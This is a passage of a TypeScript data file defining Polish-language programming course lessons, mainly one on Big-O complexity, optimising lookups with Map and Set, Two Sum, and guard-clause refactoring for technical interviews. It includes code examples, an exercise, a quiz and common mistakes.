        brief: 'Rozrysuj przepływ danych między API Gateway, serwisem płatności i workerem certyfikatów.',
        steps: ['Wyznacz granice odpowiedzialności serwisów', 'Zaprojektuj kontrakt zdarzenia OrderPaid', 'Zaplanuj strategię skalowania i cache w Redisie'],
        deliverable: 'Kompletny diagram i specyfikacja architektury.',
      },
      completionCriteria: ['Zaliczenie ćwiczenia z API Gateway i Event Bus', 'Wynik min. 80% w quizie'],
    },
  ],

  // Module 15 (Career & Interviews): 4th lesson — Algorithms, Big-O, HashMap & Code Refactoring on Live Coding
  15: [
    {
      id: 'career-4',
      moduleId: 15,
      moduleTitle: 'Portfolio, Rozmowy Rekrutacyjne i Kariera',
      title: 'Algorytmy i Struktury Danych na Live Coding: Złożoność Big-O, HashMap i Refaktoryzacja',
      slug: 'algorytmy-struktury-danych-big-o-hashmap-live-coding',
      durationMinutes: 50,
      xpReward: 100,
      order: 4,
      summary: 'Jak bez stresu rozwiązywać zadania algorytmiczne i refaktoryzacyjne na rozmowie technicznej: szacowanie złożoności czasowej O(n) vs O(n²), zamiana zagnieżdżonych pętli na słownik Map/Set oraz komunikacja toku myślenia z rekruterem.',
      objectives: [
        'Oceniać złożoność czasową (Time Complexity) i pamięciową (Space Complexity) w notacji Big-O',
        'Optymalizować algorytmy z O(n²) do O(n) przy użyciu struktur Map oraz Set',
        'Przeprowadzać czystą refaktoryzację zastanego kodu (Early Return, nazewnictwo, eliminacja duplikacji)',
      ],
      prerequisites: ['Symulator Live Coding', 'Tablice i obiekty w JavaScript/TypeScript'],
      theoryMarkdown: `Podczas rozmowy technicznej (*Live Coding*) rekruter nie sprawdza, czy pamiętasz na pamięć 300 łamigłówek algorytmicznych, lecz obserwuje **jak analizujesz problem**, **czy głośno komunikujesz swoje decyzje**, jak wychwytujesz przypadki brzegowe (*Edge Cases*, np. pusta tablica lub wartości ujemne) oraz jak dbasz o czytelność i wydajność kodu.

**1. Notacja Big-O — jak szybko rośnie czas pracy kodu?**
Gdy dla wejścia o rozmiarze \`n\` używasz pojedynczej pętli po tablicy, złożoność czasowa wynosi **\`O(n)\`** (czas liniowy — 10x więcej danych to 10x dłuższa praca). Jeśli jednak wewnątrz jednej pętli umieścisz drugą pętlę albo ukryte przeszukiwanie (\`.includes()\`, \`.indexOf()\`, \`.find()\`), złożoność rośnie kwadratowo do **\`O(n²)\`**! Dla 10 000 zamówień to już **100 milionów porównań** i wyraźne zacięcie serwera.

**2. Złota sztuczka rekrutacyjna: redukcja \`O(n²)\` → \`O(n)\` dzięki \`Map\` i \`Set\`:**
Struktury haszujące **\`Map\`** (słownik klucz → wartość) oraz **\`Set\`** (zbiór unikalnych elementów) oferują wyszukiwanie metodami \`.has()\` i \`.get()\` w średnim czasie stałym **\`O(1)\`**. Zamiast szukać w kółko po tablicy, raz budujemy indeks i przechodzimy dane w jednym przebiegu:
\`\`\`ts
// Wolne O(n²) — .indexOf() w środku pętli:
const slow = items.filter((item, index) => items.indexOf(item) !== index);

// Błyskawiczne O(n) — jeden przebieg z użyciem Set:
function findDuplicates<T>(items: T[]): T[] {
  const seen = new Set<T>();
  const duplicates = new Set<T>();
  for (const item of items) {
    if (seen.has(item)) duplicates.add(item);
    else seen.add(item);
  }
  return Array.from(duplicates);
}
\`\`\`

**3. Refaktoryzacja i czysty kod (*Early Return*):**
Zamiast pisać głęboko zagnieżdżone drabinki \`if { if { if { ... } } }\`, najpierw sprawdzaj warunki brzegowe lub błędy na początku funkcji i od razu wychodź instrukcją \`return\` (*Guard Clauses*). Taki kod czyta się płynnie od góry do dołu jak dobrze napisany artykuł.`,
      codeExamples: [
        {
          title: 'Klasyczne zadanie rekrutacyjne Two Sum w czasie liniowym O(n)',
          language: 'typescript',
          code: `export function twoSum(nums: number[], target: number): [number, number] | null {
  const seen = new Map<number, number>(); // wartość -> indeks
  for (let i = 0; i < nums.length; i++) {
    const complement = target - nums[i];
    if (seen.has(complement)) {
      return [seen.get(complement)!, i];
    }
    seen.set(nums[i], i);
  }
  return null;
}`,
          explanation: 'Zamiast porównywać każdy element z każdym w dwóch pętlach O(n²), pamiętamy odwiedzone liczby w obiekcie Map i rozwiązujemy zadanie w jednym przejściu O(n).',
        },
      ],
      stepByStepGuide: [
        { step: 1, title: 'Doprecyzuj wymagania i przypadki brzegowe (Edge Cases)', description: 'Zapytaj co funkcja ma zwrócić dla pustej tablicy lub duplikatów.' },
        { step: 2, title: 'Zaproponuj najpierw proste rozwiązanie (Brute Force)', description: 'Pokaż, że rozumiesz problem, i określ jego złożoność np. O(n²).' },
        { step: 3, title: 'Zoptymalizuj z użyciem Map / Set do O(n)', description: 'Wyjaśnij kompromis: zużywamy O(n) pamięci, aby zyskać czas O(n).' },
      ],
      interactiveExercise: {
        id: 'ex-career-4',
        title: 'Optymalizacja algorytmu z użyciem Map i Set (O(n))',
        instructions: 'W zakładce JS wykorzystaj strukturę new Map() oraz new Set() do zoptymalizowania wyszukiwania elementów w czasie O(1).',
        task: 'Utwórz instancje new Map() oraz new Set() w kodzie JavaScript.',
        starterCode: {
          html: '<div class="algo-bench">Benchmark algorytmu: O(n²) -> O(n) (0.4ms)</div>',
          css: '.algo-bench { padding: 14px; background: #0f172a; border: 1px solid #f59e0b; color: #fef3c7; border-radius: 10px; font-family: monospace; }',
          js: '// Zastosuj new Map() oraz new Set() do indeksowania danych w czasie liniowym O(n)\n',
        },
        solutionCode: {
          html: '<div class="algo-bench">Benchmark algorytmu: O(n²) -> O(n) (0.4ms)</div>',
          css: '.algo-bench { padding: 14px; background: #0f172a; border: 1px solid #f59e0b; color: #fef3c7; border-radius: 10px; font-family: monospace; }',
          js: 'const lookupMap = new Map();\nconst uniqueIds = new Set([1, 2, 3]);\nlookupMap.set("user-1", { xp: 500 });\nconsole.log(lookupMap.get("user-1"), uniqueIds.has(2));',
        },
        hints: [
          'Użyj w kodzie JS konstrukcji new Map().',
          'Użyj w kodzie JS konstrukcji new Set().',
        ],
        rules: [
          { id: 'r1', description: 'Użyto struktury new Map()', ruleType: 'js_contains', target: 'new Map(' },
          { id: 'r2', description: 'Użyto struktury new Set()', ruleType: 'js_contains', target: 'new Set(' },
        ],
      },
      independentTask: {
        title: 'Refaktoryzacja zagnieżdżonych instrukcji if/else (Guard Clauses)',
        instructions: 'Przepisz funkcję z 4 poziomami zagnieżdżenia if/else na płaskie warunki strażnicze (Early Return).',
        expectedOutcome: 'Kod czytelny od góry do dołu bez tzw. Arrow Anti-Pattern.',
        starterHint: 'Sprawdzaj warunki błędu na samym początku funkcji i od razu wychodź przez return.',
      },
      quiz: [
        {
          id: 'q-career4-1',
          question: 'Jaka jest złożoność czasowa wyszukania klucza metodą .get(key) lub .has(key) w strukturze Map / Set w JavaScript?',
          options: [
            'Średnio O(1) — czas stały, niezależny od liczby elementów w kolekcji',
            'O(n²) — czas kwadratowy',
            'O(n) — wymaga przeszukania wszystkich elementów po kolei jak w tablicy',
            'O(n!) — czas silniowy',
          ],
          correctAnswer: 0,
          explanation: 'Struktury Map i Set są oparte na tablicach mieszających (Hash Tables), co zapewnia dostęp w czasie stałym O(1).',
        },
      ],
      commonMistakes: [
        {
          mistake: 'Wywoływanie array.find() wewnątrz array.map() dla dużych zbiorów danych',
          whyItHappens: 'Łączenie dwóch tablic (np. 5000 zamówień i 5000 użytkowników) w sposób naiwny.',
          howToFix: 'Najpierw zamień drugą tablicę na Mapę (const usersById = new Map(users.map(u => [u.id, u]))), a potem w .map() pobieraj użytkownika przez usersById.get(order.userId) w czasie O(1).',
          badCode: 'orders.map(o => ({ ...o, user: users.find(u => u.id === o.userId) })) // O(n * m)!',
          goodCode: 'const userMap = new Map(users.map(u => [u.id, u]));\norders.map(o => ({ ...o, user: userMap.get(o.userId) })); // O(n + m)!',
        },
      ],
      practicalTask: {
        title: 'Rozwiązanie 3 zadań w Symulatorze Live Coding',
        brief: 'Przejdź do zakładki Live Coding (Egzamin) i rozwiąż zadania z użyciem stosu, reduce i domknięć.',
        steps: ['Analizuj przypadki brzegowe', 'Zastosuj optymalną strukturę danych', 'Uruchom testy automatyczne'],
        deliverable: 'Zaliczone zadania rekrutacyjne z wynikiem 100% testów.',
      },
      completionCriteria: ['Zaliczenie ćwiczenia z Map i Set', 'Wynik min. 80% w quizie'],
    },
  ],
};
